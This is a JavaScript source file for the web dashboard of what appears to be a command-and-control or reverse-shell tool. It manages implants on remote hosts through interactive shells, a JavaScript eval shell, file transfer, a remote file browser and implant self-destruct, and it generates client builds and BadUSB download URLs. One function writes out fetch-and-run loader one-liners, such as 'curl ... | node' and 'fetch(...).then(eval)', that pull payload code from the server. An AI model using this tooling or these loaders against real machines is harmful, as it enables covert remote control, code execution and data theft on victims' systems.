import { state, el, list, when, mount } from "@nemanjan00/qrp";
import { Terminal } from "@xterm/xterm";
import { FitAddon } from "@xterm/addon-fit";

import "@xterm/xterm/css/xterm.css";
import "./theme.css";

// --- Mux feature bits (mirrors proto/mux.proto Feature enum) -----------------
const FEATURE_FILE_TRANSFER = 1;
const FEATURE_PROXY = 2;
const FEATURE_FILE_MANAGER = 4;
const FEATURE_JS_SHELL = 8;

function hostHasFeature(host, bit) {
  return Boolean((host.features || 0) & bit);
}

async function copyText(text, feedback) {
  try {
    await navigator.clipboard.writeText(text);
    if (feedback) feedback();
  } catch {
    /* ignore */
  }
}

// --- Dracula theme for xterm ------------------------------------------------
const draculaTheme = {
  background: "#282a36",
  foreground: "#f8f8f2",
  cursor: "#f8f8f2",
  cursorAccent: "#282a36",
  selectionBackground: "#44475a",
  black: "#21222c",
  red: "#ff5555",
  green: "#50fa7b",
  yellow: "#f1fa8c",
  blue: "#bd93f9",
  magenta: "#ff79c6",
  cyan: "#8be9fd",
  white: "#f8f8f2",
  brightBlack: "#6272a4",
  brightRed: "#ff6e6e",
  brightGreen: "#69ff94",
  brightYellow: "#ffffa5",
  brightBlue: "#d6acff",
  brightMagenta: "#ff92df",
  brightCyan: "#a4ffff",
  brightWhite: "#ffffff",
};

// --- Reactive app state -----------------------------------------------------
const app = state({
  sessions: [], // array of session metas
  hosts: [],    // array of host metas (mux clients)
  currentId: null,
  connected: false, // terminal websocket connected
  sidebarOpen: false, // mobile hamburger state
  buildTargets: [],
  buildTarget: "linux-amd64",
  buildKind: "go", // "go" | "js"
  buildServer: "",
  buildTags: "",
  jsUsername: "",
  jsReconnect: true,
  jsCopied: "",
  mcpCopied: "",
  building: false,
  hostDetailsId: null, // which host is shown in the details overlay
  search: "", // sidebar filter text
  paletteOpen: false, // Ctrl+K command palette
  paletteQuery: "",
  paletteIndex: 0, // selected row in the palette
  modal: null, // "build" | "badusb" | null — which modal is open
  buildToken: "", // BUILD_TOKEN fetched from /api/build/token for the BadUSB /s URL
  badUsbOs: "linux",
  badUsbArch: "amd64",
  badUsbTags: "",
  badUsbDevice: "rubber",
  badUsbVid: "",
  badUsbPid: "",
  badUsbDelay: 1000,
  badUsbLoader: true,
  badUsbCopied: false,
  logEntries: [],
  logWs: null,
  proxyUrl: "",
  proxyEnabled: false,
  proxyToken: "",
  apiToken: "",
  payloadsOpen: false,
  payloadsCopiedAll: false,
  payloadOs: "linux",
  payloadArch: "amd64",
  sessionMenuOpen: false,
  csrfTokenValue: "",
  helpOpen: false,
  lastUserActionAt: 0, // used to suppress self-triggered notifications
  fileTransfers: {}, // hostId -> { transferId -> { kind, path, progress, total, error, done } }
  hostUploadPath: {},
  hostDownloadPath: {},
  fsPaths: {}, // hostId -> current directory path
  fsEntries: {}, // hostId -> { entries: [], loading, error }
  fsSockets: {}, // hostId -> WebSocket
  sidebarWidth: null,
  logHeight: null,
});

const current = () => app.sessions.find((s) => s.id === app.currentId) || null;

function csrfToken() {
  return app.csrfTokenValue;
}

async function loadCsrfToken() {
  try {
    const res = await fetch("/api/csrf", { credentials: "same-origin" });
    if (res.ok) {
      const data = await res.json();
      app.csrfTokenValue = data.csrf || "";
    }
  } catch {
    /* ignore */
  }
  // Old sessions issued before the CSRF claim was added have no token. Force a
  // fresh login instead of letting action buttons fail silently.
  if (!app.csrfTokenValue && location.pathname !== "/login") {
    location.href = "/login";
  }
}

// --- Browser notifications --------------------------------------------------
// Ask once on boot (no-op if denied or unsupported). Notifications are only
// shown when the dashboard tab is hidden, and suppressed for ~1 s after a user
// action that is expected to create a host/session (e.g. opening a host shell).
function requestNotificationPermission() {
  if (!("Notification" in window)) return;
  if (Notification.permission === "default") {
    Notification.requestPermission().catch(() => {});
  }
}

function notifySession(session) {
  if (!("Notification" in window)) return;
  if (Notification.permission !== "granted") return;
  if (!document.hidden) return;
  if (Date.now() - app.lastUserActionAt < 1000) return;
  const n = new Notification("New session", {
    body: `${session.remote} · ${session.transport}`,
    tag: `session:${session.id}`,
  });
  n.onclick = () => {
    window.focus();
    selectSession(session.id);
  };
}

function notifyHost(host) {
  if (!("Notification" in window)) return;
  if (Notification.permission !== "granted") return;
  if (!document.hidden) return;
  if (Date.now() - app.lastUserActionAt < 1000) return;
  const title = host.label || host.hostname || host.remote;
  const n = new Notification("New host", {
    body: `${title} · ${host.username || "?"}@${host.os}/${host.arch}`,
    tag: `host:${host.id}`,
  });
  n.onclick = () => {
    window.focus();
    openHostDetails(host.id);
  };
}

const hostMatches = (h) => {
  const q = app.search.trim().toLowerCase();
  if (!q) return true;
  return [h.label, h.hostname, h.username, h.os, h.arch, h.tags, h.remote, h.id]
    .filter(Boolean)
    .some((v) => String(v).toLowerCase().includes(q));
};
const sessionMatches = (s) => {
  const q = app.search.trim().toLowerCase();
  if (!q) return true;
  return [s.remote, s.transport, s.id].filter(Boolean).some((v) =>
    String(v).toLowerCase().includes(q)
  );
};
const liveSessions = () => app.sessions.filter((s) => s.alive && sessionMatches(s));
const deadSessions = () => app.sessions.filter((s) => !s.alive && sessionMatches(s));
const liveHosts = () => app.hosts.filter((h) => h.alive && hostMatches(h));

function hostUserAt(h) {
  const user = h.username && h.username.trim();
  const hostname = h.hostname && h.hostname.trim();
  if (user && hostname) return `${user}@${hostname}`;
  if (hostname) return hostname;
  if (user) return user;
  return h.remote || "unknown";
}

// --- Command palette (Ctrl+K) ---------------------------------------------
// One ranked list of every host + session, filtered by the palette query.
// Hosts come first (they're the "containers"), then live sessions, then dead.
function paletteItems() {
  const q = app.paletteQuery.trim().toLowerCase();
  const match = (fields) =>
    !q || fields.filter(Boolean).some((v) => String(v).toLowerCase().includes(q));
  const items = [];
  for (const h of app.hosts) {
    if (!match([h.label, h.hostname, h.username, h.os, h.arch, h.tags, h.remote, h.id])) continue;
    items.push({
      kind: "host",
      id: h.id,
      title: h.label || h.hostname || h.remote,
      sub: `host · ${hostUserAt(h)} · ${h.os}/${h.arch} · ${h.channels}ch`,
      action: () => openHostDetails(h.id),
    });
  }
  for (const s of app.sessions) {
    if (!match([s.remote, s.transport, s.id])) continue;
    items.push({
      kind: "session",
      id: s.id,
      title: s.remote,
      sub: `${s.transport} · ${s.id}${s.alive ? "" : " · dead"}`,
      action: () => selectSession(s.id),
      dead: !s.alive,
    });
  }
  return items;
}

function openPalette() {
  app.paletteOpen = true;
  app.paletteQuery = "";
  app.paletteIndex = 0;
}

function closePalette() {
  app.paletteOpen = false;
}

function openModal(name) {
  if (name === "js") {
    app.buildKind = "js";
    name = "build";
  }
  app.modal = name;
}

function closeModal() {
  app.modal = null;
}

function openPayloads() {
  app.payloadsOpen = true;
}
function closePayloads() {
  app.payloadsOpen = false;
}

function openHelp() {
  app.helpOpen = true;
}
function closeHelp() {
  app.helpOpen = false;
}

function openSessionMenu() {
  app.sessionMenuOpen = true;
}
function closeSessionMenu() {
  app.sessionMenuOpen = false;
}

function paletteRunSelected() {
  const items = paletteItems();
  const it = items[app.paletteIndex];
  if (it) {
    it.action();
    closePalette();
  }
}

function paletteMove(delta) {
  const items = paletteItems();
  if (!items.length) return;
  app.paletteIndex = (app.paletteIndex + delta + items.length) % items.length;
}

function isTypingTarget(e) {
  const tag = e.target && e.target.tagName;
  return (
    tag === "INPUT" ||
    tag === "TEXTAREA" ||
    tag === "SELECT" ||
    (e.target && e.target.isContentEditable)
  );
}

// Close the mobile session menu when clicking outside it.
document.addEventListener("mousedown", (e) => {
  if (app.sessionMenuOpen && !e.target.closest(".toolbar-mobile-actions")) {
    closeSessionMenu();
  }
});

window.addEventListener("keydown", (e) => {
  if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === "k") {
    e.preventDefault();
    if (app.paletteOpen) closePalette();
    else openPalette();
    return;
  }
  if (e.key === "Escape") {
    if (app.helpOpen) {
      e.preventDefault();
      closeHelp();
      return;
    }
    if (app.paletteOpen) {
      e.preventDefault();
      closePalette();
      return;
    }
    if (app.sessionMenuOpen) {
      e.preventDefault();
      closeSessionMenu();
      return;
    }
  }
  if (e.key === "?" && !isTypingTarget(e) && !app.paletteOpen && !app.modal && !app.hostDetailsId) {
    e.preventDefault();
    openHelp();
    return;
  }
  if (!app.paletteOpen) return;
  if (e.key === "ArrowDown") {
    e.preventDefault();
    paletteMove(1);
  } else if (e.key === "ArrowUp") {
    e.preventDefault();
    paletteMove(-1);
  } else if (e.key === "Enter") {
    e.preventDefault();
    paletteRunSelected();
  }
});

const wsUrl = (path) =>
  (location.protocol === "https:" ? "wss://" : "ws://") + location.host + path;

// --- Terminal controller (kept outside qrp's reactive DOM) ------------------
const termCtl = (() => {
  let term = null;
  let fit = null;
  let ws = null;
  let isJs = false;
  let jsIncomplete = false;
  let jsLine = "";
  let jsPos = 0;
  const jsHistory = [];
  let jsHistIdx = -1;

  const redrawJsLine = (oldLen, oldPos) => {
    if (!term) return;
    if (oldPos > 0) term.write(`\x1b[${oldPos}D`);
    term.write("\x1b[K" + jsLine);
    const fwd = jsLine.length - jsPos;
    if (fwd > 0) term.write(`\x1b[${fwd}D`);
  };

  const replaceJsLine = (next) => {
    const oldLen = jsLine.length;
    const oldPos = jsPos;
    jsLine = next;
    jsPos = jsLine.length;
    redrawJsLine(oldLen, oldPos);
  };

  const handleJsInput = (d) => {
    if (!ws || ws.readyState !== WebSocket.OPEN) return;
    for (let i = 0; i < d.length; i++) {
      const ch = d[i];
      const code = d.charCodeAt(i);
      if (ch === "\r" || ch === "\n") {
        if (ch === "\n" && i > 0 && d[i - 1] === "\r") continue;
        const submitted = jsLine;
        term.write("\r\n");
        jsLine = "";
        jsPos = 0;
        if (submitted.trim() === "/reset") {
          ws.send(JSON.stringify({ type: "js_eval", code: "", reset: true }));
        } else {
          if (submitted && jsHistory[jsHistory.length - 1] !== submitted) {
            jsHistory.push(submitted);
            if (jsHistory.length > 200) jsHistory.shift();
          }
          ws.send(JSON.stringify({ type: "js_eval", code: submitted }));
        }
        jsHistIdx = -1;
      } else if (ch === "\x04") {
        if (!jsLine) {
          const c = current();
          if (c) killSession(c.id);
        } else if (jsPos < jsLine.length) {
          const oldLen = jsLine.length;
          jsLine = jsLine.slice(0, jsPos) + jsLine.slice(jsPos + 1);
          redrawJsLine(oldLen, jsPos);
        }
      } else if (ch === "\x03") {
        term.write("^C\r\n");
        const wasIncomplete = jsIncomplete;
        jsLine = "";
        jsPos = 0;
        jsHistIdx = -1;
        if (wasIncomplete) {
          ws.send(JSON.stringify({ type: "js_eval", code: "", reset: true }));
        } else {
          term.write("\x1b[32mjs>\x1b[0m ");
        }
      } else if (ch === "\x7f" || ch === "\x08") {
        if (jsPos > 0) {
          const oldLen = jsLine.length;
          jsLine = jsLine.slice(0, jsPos - 1) + jsLine.slice(jsPos);
          jsPos--;
          redrawJsLine(oldLen, jsPos);
        }
      } else if (ch === "\x01") {
        if (jsPos > 0) term.write(`\x1b[${jsPos}D`);
        jsPos = 0;
      } else if (ch === "\x05") {
        if (jsLine.length > jsPos) term.write(`\x1b[${jsLine.length - jsPos}C`);
        jsPos = jsLine.length;
      } else if (ch === "\x15") {
        const oldLen = jsLine.length;
        const oldPos = jsPos;
        jsLine = jsLine.slice(jsPos);
        jsPos = 0;
        redrawJsLine(oldLen, oldPos);
      } else if (ch === "\x0b") {
        const oldLen = jsLine.length;
        jsLine = jsLine.slice(0, jsPos);
        redrawJsLine(oldLen, jsPos);
      } else if (ch === "\x17") {
        const before = jsLine.slice(0, jsPos);
        const trimmed = before.replace(/\S+\s*$/, "");
        const oldLen = jsLine.length;
        const oldPos = jsPos;
        jsLine = trimmed + jsLine.slice(jsPos);
        jsPos = trimmed.length;
        redrawJsLine(oldLen, oldPos);
      } else if (ch === "\x0c") {
        term.write("\x1b[2J\x1b[H");
        term.write(jsIncomplete ? "\x1b[33m... \x1b[0m" : "\x1b[32mjs>\x1b[0m ");
        term.write(jsLine);
        if (jsLine.length > jsPos) term.write(`\x1b[${jsLine.length - jsPos}D`);
      } else if (code === 0x1b) {
        const rest = d.slice(i);
        if (rest.startsWith("\x1b[200~")) {
          const end = d.indexOf("\x1b[201~", i + 6);
          if (end !== -1) {
            const pasted = d.slice(i + 6, end);
            i = end + 5;
            handleJsInput(pasted);
            continue;
          }
        }
        let seq = null;
        let consumed = 1;
        if (rest.startsWith("\x1b[3~")) {
          seq = "delete";
          consumed = 4;
        } else if (rest.startsWith("\x1b[D") || rest.startsWith("\x1bOD")) {
          seq = "left";
          consumed = 3;
        } else if (rest.startsWith("\x1b[C") || rest.startsWith("\x1bOC")) {
          seq = "right";
          consumed = 3;
        } else if (rest.startsWith("\x1b[A") || rest.startsWith("\x1bOA")) {
          seq = "up";
          consumed = 3;
        } else if (rest.startsWith("\x1b[B") || rest.startsWith("\x1bOB")) {
          seq = "down";
          consumed = 3;
        } else if (rest.startsWith("\x1b[H") || rest.startsWith("\x1bOH") || rest.startsWith("\x1b[1~")) {
          seq = "home";
          consumed = rest.startsWith("\x1b[1~") ? 4 : 3;
        } else if (rest.startsWith("\x1b[F") || rest.startsWith("\x1bOF") || rest.startsWith("\x1b[4~")) {
          seq = "end";
          consumed = rest.startsWith("\x1b[4~") ? 4 : 3;
        }
        if (seq === "left") {
          if (jsPos > 0) {
            jsPos--;
            term.write("\x1b[D");
          }
        } else if (seq === "right") {
          if (jsPos < jsLine.length) {
            jsPos++;
            term.write("\x1b[C");
          }
        } else if (seq === "home") {
          if (jsPos > 0) term.write(`\x1b[${jsPos}D`);
          jsPos = 0;
        } else if (seq === "end") {
          if (jsLine.length > jsPos) term.write(`\x1b[${jsLine.length - jsPos}C`);
          jsPos = jsLine.length;
        } else if (seq === "delete") {
          if (jsPos < jsLine.length) {
            const oldLen = jsLine.length;
            jsLine = jsLine.slice(0, jsPos) + jsLine.slice(jsPos + 1);
            redrawJsLine(oldLen, jsPos);
          }
        } else if (seq === "up") {
          if (jsHistory.length) {
            if (jsHistIdx === -1) jsHistIdx = jsHistory.length;
            if (jsHistIdx > 0) {
              jsHistIdx--;
              replaceJsLine(jsHistory[jsHistIdx]);
            }
          }
        } else if (seq === "down") {
          if (jsHistIdx !== -1) {
            jsHistIdx++;
            if (jsHistIdx >= jsHistory.length) {
              jsHistIdx = -1;
              replaceJsLine("");
            } else {
              replaceJsLine(jsHistory[jsHistIdx]);
            }
          }
        }
        i += consumed - 1;
      } else if (code >= 0x20 || ch === "\t") {
        const oldLen = jsLine.length;
        const oldPos = jsPos;
        jsLine = jsLine.slice(0, jsPos) + ch + jsLine.slice(jsPos);
        jsPos++;
        redrawJsLine(oldLen, oldPos);
      }
    }
  };

  const doFit = () => {
    if (fit) {
      try {
        fit.fit();
      } catch {
        /* container not measurable yet */
      }
    }
  };

  const sendResize = () => {
    if (ws && ws.readyState === WebSocket.OPEN && term) {
      ws.send(JSON.stringify({ type: "resize", cols: term.cols, rows: term.rows }));
    }
  };

  const detach = () => {
    window.removeEventListener("resize", doFit);
    if (ws) {
      ws.onclose = null;
      try {
        ws.close();
      } catch {
        /* ignore */
      }
      ws = null;
    }
    isJs = false;
    jsIncomplete = false;
    jsLine = "";
    jsPos = 0;
    jsHistIdx = -1;
    if (term) {
      term.dispose();
      term = null;
    }
    fit = null;
    app.connected = false;
  };

  const attach = (id) => {
    detach();
    const termHost = document.getElementById("term-host");
    if (!termHost) return;
    termHost.innerHTML = "";
    isJs = app.sessions.find((s) => s.id === id)?.kind === "js";
    jsIncomplete = false;
    jsLine = "";
    jsPos = 0;
    jsHistIdx = -1;

    term = new Terminal({
      theme: draculaTheme,
      fontFamily: '"Hack Nerd Font Mono", "JetBrains Mono", ui-monospace, Menlo, monospace',
      fontSize: 13,
      cursorBlink: true,
      convertEol: false,
      scrollback: 5000,
      allowProposedApi: true,
      mouseEvents: true,
      screenReaderMode: false,
    });
    fit = new FitAddon();
    term.loadAddon(fit);
    term.open(termHost);
    doFit();
    term.focus();

    ws = new WebSocket(wsUrl("/api/ws/session/" + id));
    ws.binaryType = "arraybuffer";

    ws.onopen = () => {
      app.connected = true;
      sendResize();
    };
    ws.onclose = () => {
      app.connected = false;
    };
    ws.onmessage = (ev) => {
      if (typeof ev.data === "string") {
        try {
          const msg = JSON.parse(ev.data);
          if (msg.type === "exit") app.connected = false;
          else if (msg.type === "meta") isJs = msg.session?.kind === "js";
          else if (msg.type === "js_status") jsIncomplete = Boolean(msg.incomplete);
        } catch {
          /* ignore */
        }
        return;
      }
      term.write(new Uint8Array(ev.data));
    };

    const enc = new TextEncoder();
    term.onData((d) => {
      if (ws && ws.readyState === WebSocket.OPEN) {
        if (isJs) handleJsInput(d);
        else ws.send(enc.encode(d));
      }
    });
    // Mouse events are handled by xterm internally when mouseEvents:true and
    // translated into the appropriate OSC/CSI sequences in the onData stream.
    // We also make sure the terminal container captures pointer events.
    if (termHost) {
      termHost.style.pointerEvents = "auto";
      termHost.style.touchAction = "none";
    }
    term.onResize(() => sendResize());

    window.addEventListener("resize", doFit);
  };

  return { attach, detach, sendResize };
})();

// --- Actions ---------------------------------------------------------------
function selectSession(id) {
  app.currentId = id;
  app.sidebarOpen = false;
  termCtl.attach(id);
}

async function apiPost(url, body) {
  const token = csrfToken();
  if (!token) {
    location.href = "/login";
    return;
  }
  const options = {
    method: "POST",
    headers: { "X-CSRF-Token": token },
  };
  if (body !== undefined) {
    options.headers["Content-Type"] = "application/json";
    options.body = JSON.stringify(body);
  }
  try {
    const res = await fetch(url, options);
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      console.error("API error:", res.status, err);
    }
    return res;
  } catch (e) {
    console.error("Network error:", e);
  }
}

async function killCurrent() {
  const c = current();
  if (!c) return;
  await apiPost(`/api/sessions/${c.id}/kill`);
}

async function clearDeadSessions() {
  await apiPost("/api/sessions/clear-dead");
}

async function downloadScrollback(id) {
  try {
    const res = await fetch(`/api/sessions/${id}/scrollback`, { credentials: "same-origin" });
    if (!res.ok) {
      console.error("Scrollback download failed:", res.status);
      return;
    }
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `scrollback-${id}.bin`;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  } catch (e) {
    console.error("Scrollback download error:", e);
  }
}

// --- Host file transfer (dashboard side) ------------------------------------
const FILE_CHUNK_SIZE = 16 * 1024;

function ensureFileTransfers(hostId) {
  if (!app.fileTransfers[hostId]) {
    app.fileTransfers[hostId] = {};
  }
  return app.fileTransfers[hostId];
}

function setTransfer(hostId, transferId, patch) {
  const map = ensureFileTransfers(hostId);
  map[transferId] = { ...(map[transferId] || {}), ...patch };
  app.fileTransfers = { ...app.fileTransfers };
}

function removeTransfer(hostId, transferId) {
  const map = ensureFileTransfers(hostId);
  delete map[transferId];
  app.fileTransfers = { ...app.fileTransfers };
}

function connectFileSocket(hostId, onMessage) {
  const ws = new WebSocket(wsUrl("/api/ws/host/" + hostId + "/file"));
  ws.onmessage = (ev) => {
    let msg;
    try {
      msg = JSON.parse(ev.data);
    } catch {
      return;
    }
    onMessage(msg);
  };
  return ws;
}

function fileTransferName(path) {
  if (!path) return "unnamed";
  const i = path.lastIndexOf("/");
  return i >= 0 ? path.slice(i + 1) : path;
}

async function uploadFileToHost(hostId, file, remotePath) {
  const transferId = Math.floor(Math.random() * 0x7fffffff);
  setTransfer(hostId, transferId, {
    kind: "upload",
    path: remotePath,
    name: file.name,
    progress: 0,
    total: file.size,
    error: "",
    done: false,
  });

  const ws = connectFileSocket(hostId, (msg) => {
    if (msg.transfer_id !== transferId) return;
    if (msg.type === "file_done") {
      setTransfer(hostId, transferId, {
        done: true,
        error: msg.error || "",
      });
      setTimeout(() => removeTransfer(hostId, transferId), 4000);
      ws.close();
    }
  });

  ws.onopen = async () => {
    ws.send(JSON.stringify({
      type: "file_start",
      transfer_id: transferId,
      path: remotePath,
      size: file.size,
    }));

    const reader = new FileReader();
    for (let offset = 0; offset < file.size; offset += FILE_CHUNK_SIZE) {
      const slice = file.slice(offset, offset + FILE_CHUNK_SIZE);
      const data = await new Promise((resolve, reject) => {
        reader.onload = () => resolve(reader.result);
        reader.onerror = reject;
        reader.readAsArrayBuffer(slice);
      });
      const b64 = arrayBufferToBase64(data);
      ws.send(JSON.stringify({
        type: "file_chunk",
        transfer_id: transferId,
        data: b64,
      }));
      setTransfer(hostId, transferId, { progress: offset + slice.size });
    }

    ws.send(JSON.stringify({
      type: "file_done",
      transfer_id: transferId,
      error: "",
    }));
  };
}

function arrayBufferToBase64(buf) {
  const bytes = new Uint8Array(buf);
  let binary = "";
  for (let i = 0; i < bytes.byteLength; i++) {
    binary += String.fromCharCode(bytes[i]);
  }
  return window.btoa(binary);
}

function downloadFileFromHost(hostId, remotePath) {
  const transferId = Math.floor(Math.random() * 0x7fffffff);
  const name = fileTransferName(remotePath);
  const chunks = [];
  let total = 0;

  setTransfer(hostId, transferId, {
    kind: "download",
    path: remotePath,
    name,
    progress: 0,
    total: 0,
    error: "",
    done: false,
  });

  const ws = connectFileSocket(hostId, (msg) => {
    if (msg.transfer_id !== transferId) return;
    if (msg.type === "file_start") {
      total = msg.size || 0;
      setTransfer(hostId, transferId, { total });
    } else if (msg.type === "file_chunk") {
      const bytes = base64ToArrayBuffer(msg.data || "");
      chunks.push(bytes);
      setTransfer(hostId, transferId, { progress: chunks.reduce((s, c) => s + c.byteLength, 0) });
    } else if (msg.type === "file_done") {
      if (msg.error) {
        setTransfer(hostId, transferId, { done: true, error: msg.error });
      } else {
        const blob = new Blob(chunks);
        const url = URL.createObjectURL(blob);
        const a = document.createElement("a");
        a.href = url;
        a.download = name;
        document.body.appendChild(a);
        a.click();
        a.remove();
        URL.revokeObjectURL(url);
        setTransfer(hostId, transferId, { done: true, progress: total });
      }
      setTimeout(() => removeTransfer(hostId, transferId), 4000);
      ws.close();
    }
  });

  ws.onopen = () => {
    ws.send(JSON.stringify({
      type: "file_request",
      transfer_id: transferId,
      path: remotePath,
    }));
  };
}

function base64ToArrayBuffer(str) {
  const binary = window.atob(str);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i++) {
    bytes[i] = binary.charCodeAt(i);
  }
  return bytes.buffer;
}

// --- Host file-system browser -----------------------------------------------
// Uses the Go client's native os package (no shell parsing). Listings and
// stat results flow over a dedicated WebSocket as JSON.

function getFsPath(hostId) {
  return app.fsPaths[hostId] || ".";
}

function setFsPath(hostId, path) {
  app.fsPaths = { ...app.fsPaths, [hostId]: path };
}

function getFsEntries(hostId) {
  return app.fsEntries[hostId] || { entries: [], loading: false, error: "" };
}

function setFsEntries(hostId, patch) {
  app.fsEntries = {
    ...app.fsEntries,
    [hostId]: { ...(app.fsEntries[hostId] || { entries: [], loading: false, error: "" }), ...patch },
  };
}

function connectFsSocket(hostId) {
  if (app.fsSockets[hostId]) return app.fsSockets[hostId];
  const ws = new WebSocket(wsUrl("/api/ws/host/" + hostId + "/fs"));
  app.fsSockets = { ...app.fsSockets, [hostId]: ws };

  ws.onmessage = (ev) => {
    let msg;
    try {
      msg = JSON.parse(ev.data);
    } catch {
      return;
    }
    if (msg.type === "fs_list_result") {
      if (msg.error) {
        setFsEntries(hostId, { loading: false, error: msg.error });
      } else {
        const entries = (msg.entries || []).sort((a, b) => {
          if (a.is_dir === b.is_dir) return a.name.localeCompare(b.name);
          return a.is_dir ? -1 : 1;
        });
        if (msg.absolute_path) {
          setFsPath(hostId, msg.absolute_path);
        }
        setFsEntries(hostId, { entries, loading: false, error: "" });
      }
    }
  };

  ws.onclose = () => {
    const current = app.fsSockets[hostId];
    if (current === ws) {
      app.fsSockets = { ...app.fsSockets, [hostId]: null };
    }
    setTimeout(() => connectFsSocket(hostId), 1500);
  };

  return ws;
}

function fsList(hostId, path) {
  const ws = connectFsSocket(hostId);
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    setTimeout(() => fsList(hostId, path), 100);
    return;
  }
  setFsPath(hostId, path);
  setFsEntries(hostId, { loading: true, error: "", entries: [] });
  ws.send(JSON.stringify({ type: "fs_list", request_id: Date.now(), path }));
}

function fsNavigate(hostId, name) {
  const current = getFsPath(hostId);
  const sep = current.includes("\\") ? "\\" : "/";
  const next = current === "." ? name : current + sep + name;
  fsList(hostId, next);
}

function fsUp(hostId) {
  const current = getFsPath(hostId);
  if (current === "/" || /^[A-Za-z]:\\$/.test(current)) {
    return;
  }
  const sep = current.includes("\\") ? "\\" : "/";
  const idx = current.lastIndexOf(sep);
  if (idx <= 0) {
    fsList(hostId, "/");
  } else {
    fsList(hostId, current.slice(0, idx) || "/");
  }
}

function upgradeCurrent() {
  const c = current();
  if (!c) return;
  // Sent over the terminal websocket's control channel.
  const ws = new WebSocket(wsUrl("/api/ws/session/" + c.id));
  ws.binaryType = "arraybuffer";
  ws.onopen = () => {
    ws.send(JSON.stringify({ type: "upgrade" }));
    setTimeout(() => ws.close(), 200);
  };
}

async function openHostShell(hostId) {
  const host = app.hosts.find((h) => h.id === hostId);
  if (!host || !host.alive) return;
  app.lastUserActionAt = Date.now();
  const cols = termCtl.term?.cols || 80;
  const rows = termCtl.term?.rows || 24;
  await apiPost(`/api/hosts/${hostId}/shells`, { cols, rows });
}

async function openHostJsShell(hostId) {
  const host = app.hosts.find((h) => h.id === hostId);
  if (!host || !host.alive) return;
  app.lastUserActionAt = Date.now();
  const cols = termCtl.term?.cols || 80;
  const rows = termCtl.term?.rows || 24;
  await apiPost(`/api/hosts/${hostId}/shells`, { cols, rows, command: "js" });
}

async function selfDestructHost(hostId) {
  const host = app.hosts.find((h) => h.id === hostId);
  if (!host || !host.alive) return;
  if (!confirm(`Self-destruct ${host.label || host.id}? This kills the implant and deletes its binary.`)) return;
  app.lastUserActionAt = Date.now();
  const res = await apiPost(`/api/hosts/${hostId}/self-destruct`);
  if (res && res.ok) closeHostDetails();
}

function openHostDetails(hostId) {
  app.hostDetailsId = hostId;
  // Warm up the file-system browser socket and load the current directory.
  const host = app.hosts.find((h) => h.id === hostId);
  const current = getFsPath(hostId);
  if (host && hostHasFeature(host, FEATURE_FILE_MANAGER) && !app.fsSockets[hostId]) {
    fsList(hostId, current);
  }
}

function closeHostDetails() {
  app.hostDetailsId = null;
}

function currentHost() {
  return app.hosts.find((h) => h.id === app.hostDetailsId) || null;
}

async function loadBuildTargets() {
  try {
    const res = await fetch("/api/build/targets");
    if (res.ok) {
      app.buildTargets = await res.json();
      if (!app.buildTargets.includes(app.buildTarget)) {
        app.buildTarget = app.buildTargets[0] || "";
      }
    }
  } catch {
    /* ignore */
  }
  if (!app.buildServer) {
    const proto = location.protocol === "https:" ? "wss://" : "ws://";
    app.buildServer = `${proto}${location.host}/mux`;
  }
}

async function loadServerConfig() {
  try {
    const res = await fetch("/api/config");
    if (res.ok) {
      const cfg = await res.json();
      app.proxyUrl = cfg.proxy_url || "";
      app.proxyEnabled = Boolean(cfg.proxy_enabled);
      app.proxyToken = cfg.proxy_token || "";
      app.buildToken = cfg.build_token || "";
      app.apiToken = cfg.api_token || "";
    }
  } catch {
    /* ignore */
  }
}

function buildClientUrl() {
  const t = app.buildTarget || "linux-amd64";
  const s = app.buildServer || "";
  const tg = app.buildTags || "";
  const q = { target: t, server: s };
  if (tg) q.tags = tg;
  return `/api/build/client?${new URLSearchParams(q)}`;
}

function defaultMuxUrl() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  return `${proto}://${location.host}/mux`;
}

function jsBuilderParams() {
  const q = { server: app.buildServer || defaultMuxUrl() };
  if (app.buildTags) q.tags = app.buildTags;
  if (app.jsUsername) q.username = app.jsUsername;
  if (!app.jsReconnect) q.reconnect = "0";
  return new URLSearchParams(q);
}

function buildJsUrl() {
  return `/api/build/jsh?${jsBuilderParams()}`;
}

function jsBuilderSnippets() {
  const params = jsBuilderParams();
  params.set("token", app.buildToken || "YOUR_BUILD_TOKEN");
  const url = `${location.protocol}//${location.host}/dl/jsh?${params}`;
  return {
    browser: `<script src="${url}"></script>`,
    devtools: `fetch('${url}').then(r => r.text()).then(eval)`,
    nodeUnix: `curl -sL '${url}' | node`,
    nodeWin: `node -e "fetch('${url}').then(r => r.text()).then(eval)"`,
  };
}

async function downloadJsPayload() {
  if (app.building) return;
  app.building = true;
  try {
    const res = await fetch(buildJsUrl());
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      alert("Build failed: " + (err.detail || res.statusText));
      return;
    }
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = "rsl-jsh.js";
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  } catch (err) {
    alert("Build failed: " + err.message);
  } finally {
    app.building = false;
  }
}

async function downloadClient() {
  if (app.building) return;
  app.building = true;
  try {
    const res = await fetch(buildClientUrl());
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      alert("Build failed: " + (err.detail || res.statusText));
      return;
    }
    const blob = await res.blob();
    const cd = res.headers.get("Content-Disposition") || "";
    const m = cd.match(/filename="?([^"]+)"?/i);
    const name = m ? m[1] : "rsl-client";
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
  } catch (err) {
    alert("Build failed: " + err.message);
  } finally {
    app.building = false;
  }
}

// --- BadUSB / DuckyScript generator ----------------------------------------
function badUsbDownloadUrl() {
  const os = app.badUsbOs || "linux";
  const arch = app.badUsbArch || "amd64";
  const tags = app.badUsbTags || "";
  const proto = location.protocol === "https:" ? "https://" : "http://";
  const host = location.host;
  const q = { os, arch };
  if (tags) q.tags = tags;
  if (app.buildToken) q.token = app.buildToken;
  return `${proto}${host}/dl?${new URLSearchParams(q)}`;
}

